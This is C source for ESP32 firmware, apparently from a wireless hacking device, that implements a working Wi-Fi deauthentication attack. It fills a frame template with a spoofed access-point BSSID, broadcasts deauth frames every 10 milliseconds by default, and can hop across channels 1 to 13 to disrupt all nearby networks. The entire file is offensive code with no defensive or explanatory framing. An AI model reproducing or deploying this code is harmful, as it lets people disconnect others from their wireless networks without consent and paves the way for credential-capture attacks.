#include "wifi_deauth.h"
#include "esp_err.h"
#include "esp_log.h"
#include "esp_wifi.h"
#include "wifi_manager.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include <string.h>

static const char *TAG = "deauth";

static volatile bool s_running = false;
static volatile uint32_t s_deauth_count = 0;
static TaskHandle_t s_deauth_task = NULL;
static uint8_t s_target_bssid[6] = {0};
static uint8_t s_target_client[6] = {0};
static uint8_t s_target_channel = 1;
static bool s_channel_hopping = false;

/*
 * IEEE 802.11 Deauthentication frame structure:
 * - Frame Control (2 bytes)
 * - Duration (2 bytes)
 * - Destination Address (6 bytes)
 * - Source Address (6 bytes)
 * - BSSID (6 bytes)
 * - Sequence Control (2 bytes)
 * - Reason Code (2 bytes)
 */
static const uint8_t deauth_frame_template[] = {
    /* Frame Control - Deauthentication */
    0xC0,
    0x00,
    /* Duration */
    0x00,
    0x00,
    /* Destination (broadcast) */
    0xFF,
    0xFF,
    0xFF,
    0xFF,
    0xFF,
    0xFF,
    /* Source (BSSID - to be filled) */
    0x00,
    0x00,
    0x00,
    0x00,
    0x00,
    0x00,
    /* BSSID (to be filled) */
    0x00,
    0x00,
    0x00,
    0x00,
    0x00,
    0x00,
    /* Sequence Control */
    0x00,
    0x00,
    /* Reason Code: Unspecified (1) */
    0x01,
    0x00,
};

static void deauth_task(void *pvParam) {
  ESP_LOGI(TAG, "Deauth task started, target channel: %d", s_target_channel);

  uint8_t frame[sizeof(deauth_frame_template)];
  memcpy(frame, deauth_frame_template, sizeof(frame));

  /* Destination */
  memcpy(frame + 4, s_target_client, 6);

  /* Fill in BSSID as source and BSSID fields */
  memcpy(frame + 10, s_target_bssid, 6); /* Source */
  memcpy(frame + 16, s_target_bssid, 6); /* BSSID */

  if (!s_channel_hopping) {
    esp_wifi_set_channel(s_target_channel, WIFI_SECOND_CHAN_NONE);
  }

  uint8_t current_channel = 1;

  while (s_running) {
    if (s_channel_hopping) {
      /* Safeguard: If someone is connected to our AP, do NOT hop channels */
      wifi_sta_list_t sta_list;
      esp_wifi_ap_get_sta_list(&sta_list);

      if (sta_list.num == 0) {
        esp_wifi_set_channel(current_channel, WIFI_SECOND_CHAN_NONE);
        s_target_channel = current_channel;
        current_channel++;
        if (current_channel > 13)
          current_channel = 1;
      } else {
        /* Stick to AP channel if users are connected */
        uint8_t prim;
        wifi_second_chan_t sec;
        esp_wifi_get_channel(&prim, &sec);
        s_target_channel = prim;
      }
    }

    /* Send deauth frame — try STA then AP interface (IDF/board dependent) */
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
    if (err != ESP_OK) {
      err = esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false);
    }
    if (err == ESP_OK) {
      s_deauth_count++;
    }

    /* Small delay between frames */
    vTaskDelay(pdMS_TO_TICKS(s_channel_hopping ? 50 : 10));
  }

  ESP_LOGI(TAG, "Deauth task stopped. Sent %lu frames",
           (unsigned long)s_deauth_count);
  wifi_manager_restore_ap_channel();
  s_deauth_task = NULL;
  vTaskDelete(NULL);
}

esp_err_t wifi_deauth_start(const uint8_t *bssid, const uint8_t *client_mac,
                            uint8_t channel) {
  if (s_running) {
    ESP_LOGW(TAG, "Deauth already running");
    return ESP_OK;
  }

  if (bssid) {
    memcpy(s_target_bssid, bssid, 6);
  } else {
    memset(s_target_bssid, 0xFF, 6); /* Broadcast */
  }

  if (client_mac) {
    memcpy(s_target_client, client_mac, 6);
  } else {
    memset(s_target_client, 0xFF, 6);
  }

  s_channel_hopping = (channel == 0);
  s_target_channel = s_channel_hopping ? 1 : channel;
  s_deauth_count = 0;
  s_running = true;

  xTaskCreate(deauth_task, "deauth", 4096, NULL, 5, &s_deauth_task);

  ESP_LOGI(TAG, "Deauth started on channel %d (Hopping: %d)", s_target_channel,
           s_channel_hopping);
  return ESP_OK;
}

esp_err_t wifi_deauth_stop(void) {
  if (!s_running)
    return ESP_OK;

  ESP_LOGI(TAG, "Stopping deauth...");
  s_running = false;

  /* Wait for task to finish */
  vTaskDelay(pdMS_TO_TICKS(100));

  return ESP_OK;
}

bool wifi_deauth_is_running(void) { return s_running; }

uint32_t wifi_deauth_get_count(void) { return s_deauth_count; }
